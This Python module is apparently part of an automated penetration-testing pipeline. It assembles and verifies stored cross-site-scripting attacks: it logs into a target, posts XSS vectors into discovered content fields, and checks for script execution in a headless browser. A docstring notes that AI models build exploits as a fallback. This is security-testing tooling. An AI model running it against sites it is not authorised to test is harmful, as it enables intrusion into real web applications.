#!/usr/bin/env python3
"""Deterministic stored/reflected XSS prober (fixed-tool for ch.4), driven by DISCOVERED structure.

Everything a stored-XSS check needs is recovered without AI:
  * the WRITE contract (method, path, exact fields)         -- contract_discovery (JS literals)
  * the CONTENT field that lands in the page                -- field-name heuristic
  * the RENDER route that displays it + the id-read endpoint -- discover_render_routes
  * an authenticated session                                 -- the login jar
So we assemble the exploit the same way a pentester would, with ZERO model calls, and hand the
exploit/control pair to the FIXED referee. The model (tier-2/3) stays as a fallback for sinks this
deterministic assembler can't wire (unusual render routes, non-id surfaces).

Generic by construction: the field/route matching is by common nouns and name patterns, not any
target's specifics; the mechanism (store a nonce-tagged vector -> locate the item -> render it in a
real browser -> confirm execution) is the universal shape of stored-XSS verification.
"""
from __future__ import annotations

import json
import re
import subprocess
import uuid
from typing import Optional

from . import verifier as V
from . import browser as BR

# field whose value is rendered into the page (ranked: an explicit HTML/content sink first)
_CONTENT_RANK = [r"html", r"content", r"body", r"text", r"desc", r"comment", r"message", r"detail"]


def _dummy(field: str) -> str:
    """A TYPE-PLAUSIBLE throwaway value inferred from the field name, so a create isn't rejected for
    a malformed field (an invalid date / email) before our payload is ever stored. Generic by name
    pattern, not per-target."""
    f = field.lower()
    if re.search(r"date|time", f):
        return "2026-01-01"
    if re.search(r"mail", f):
        return "probe@example.com"
    if re.search(r"phone|tel|mobile", f):
        return "12345678901"
    if re.search(r"cover|avatar|img|image|photo|url|link|icon|file", f):
        return ""
    if re.search(r"count|num|age|level|sort|order|price|qty|amount|year", f):
        return "1"
    return "probe"


def pick_content_field(fields: list[str]) -> Optional[str]:
    for pat in _CONTENT_RANK:
        for f in fields:
            if re.search(pat, f, re.I):
                return f
    # fall back to the longest-named non-id/meta field (most likely the free-text body)
    cand = [f for f in fields if f.lower() not in ("id", "date", "cover", "author", "title", "status")]
    return max(cand, key=len) if cand else (fields[0] if fields else None)


def _token(path: str) -> str:
    segs = [s for s in path.split("?")[0].split("/") if s and s not in ("api", "admin", "content")]
    return segs[-1] if segs else ""


def pick_render_route(token: str, spa_routes: list[str]) -> list[str]:
    """Reader routes that DISPLAY the item, ranked: public (non-admin) routes sharing the noun first."""
    tok = token.rstrip("s")
    hit = [r for r in spa_routes if tok and tok in r]
    pub = [r for r in hit if "admin" not in r]
    ranked = pub + [r for r in hit if r not in pub]
    # a reader route usually takes ?id=; also try a path-param form
    out = []
    for r in ranked:
        out.append(r.rstrip("/") + "?id={id}")
        out.append(r.rstrip("/") + "/{id}")
    return out


def pick_id_endpoint(token: str, item_reads: list[str]) -> Optional[str]:
    tok = token.rstrip("s")
    hit = [e for e in item_reads if tok and tok in e]
    return (hit or item_reads or [None])[0]


def _curl_store(base: str, method: str, path: str, body: dict, jar: Optional[str]) -> tuple[int, str]:
    args = ["curl", "-s", "-w", "\nHTTPSTATUS:%{http_code}", "--max-time", "12",
            "-X", method, "-H", "Content-Type: application/json", "-d", json.dumps(body)]
    if jar:
        args += ["-b", jar, "-c", jar]
    args.append(base.rstrip("/") + path)
    try:
        out = subprocess.run(args, capture_output=True, text=True, timeout=16).stdout
    except Exception as e:
        return 0, f"<{e}>"
    status = 0
    if "HTTPSTATUS:" in out:
        out, _, s = out.rpartition("\nHTTPSTATUS:")
        status = int(s.strip()) if s.strip().isdigit() else 0
    return status, out


def build_probe(base: str, *, contract, content_field: str, render_forms: list[str],
                id_endpoint: Optional[str], jar: Optional[str], browser,
                id_max: Optional[int] = None) -> V.Probe:
    """Compile the discovered pieces into a referee Probe. exploit sweeps real XSS vectors into the
    content field; control stores a benign string. Both store -> locate by nonce -> render -> read
    the canary. The referee confirms only on (exploit executes, control silent)."""
    fields = [f for f in contract.fields if f.lower() != "id"]   # id is server-assigned on create

    def _store_and_render(value: str, nonce: str) -> bool:
        body = {f: _dummy(f) for f in fields}
        body[content_field] = value
        _curl_store(base, contract.method, contract.path, body, jar)
        rid = BR.locate_id(base, id_endpoint, nonce, jar=jar, id_max=id_max) if id_endpoint else None
        forms = render_forms if rid else []
        for form in forms:
            url = base + form.replace("{id}", rid)
            if browser.executed(url, nonce, jar=jar, base=base):
                return True
        return False

    def probe(is_exploit: bool) -> V.Signal:
        nonce = uuid.uuid4().hex[:10].upper()
        if is_exploit:
            for vec in BR.xss_vectors(nonce):
                if _store_and_render(vec, nonce):
                    return V.browser_exec(True, f"stored payload executed in headless DOM (canary {nonce})")
            return V.browser_exec(False, "no vector executed after store+render")
        fired = _store_and_render("benign-text-" + nonce, nonce)
        return V.browser_exec(fired, "control benign text (should not execute)")

    return probe


def _fresh_jar(base: str, creds: dict) -> Optional[str]:
    """Log in into a DEDICATED jar, isolated from the shared session (which other endpoint probes --
    e.g. failed-login SQLi attempts on /api/login -- can clobber by writing cookies). A stored-XSS
    store needs a live privileged session, so we establish our own."""
    if not creds:
        return None
    jar = f"/tmp/xt_xssjar_{uuid.uuid4().hex[:8]}"
    subprocess.run(["curl", "-s", "--max-time", "12", "-c", jar, "-X", "POST",
                    base.rstrip("/") + creds["path"], "-H", "Content-Type: application/json",
                    "-d", json.dumps({"username": creds["user"], "password": creds["pw"]})],
                   capture_output=True, text=True, timeout=16)
    return jar


def build_from_structure(ep: dict, ctx: dict):
    """Assemble the probe from ctx (contracts + render routes + jar + browser). Returns (probe, info)
    or (None, reason) when the structure is insufficient (then the pipeline falls back to the model)."""
    browser = ctx.get("browser")
    if browser is None or not getattr(browser, "available", False):
        return None, "no browser channel"
    contracts = ctx.get("contracts") or []
    tgt = ep["path"].split("?")[0].rstrip("/")
    contract = next((c for c in contracts if c.path.split("?")[0].rstrip("/") == tgt and c.fields), None)
    if contract is None:
        return None, "no write contract for this endpoint"
    content_field = pick_content_field(contract.fields)
    if not content_field:
        return None, "no content field in contract"
    rr = ctx.get("render_routes") or {}
    token = _token(ep["path"])
    render_forms = pick_render_route(token, rr.get("spa_routes", []))
    id_endpoint = pick_id_endpoint(token, rr.get("item_read_endpoints", []))
    if not render_forms or not id_endpoint:
        return None, f"no render route / id endpoint matched for '{token}'"
    # fresh, isolated privileged session for the store (the shared jar may be clobbered by other probes)
    jar = _fresh_jar(ctx["base"], ctx.get("login_creds")) or ctx.get("jar")
    probe = build_probe(ctx["base"], contract=contract, content_field=content_field,
                        render_forms=render_forms, id_endpoint=id_endpoint,
                        jar=jar, browser=browser)
    info = (f"contract={contract.method} {contract.path} field={content_field} "
            f"render={render_forms[0]} id_probe={id_endpoint}")
    return probe, info
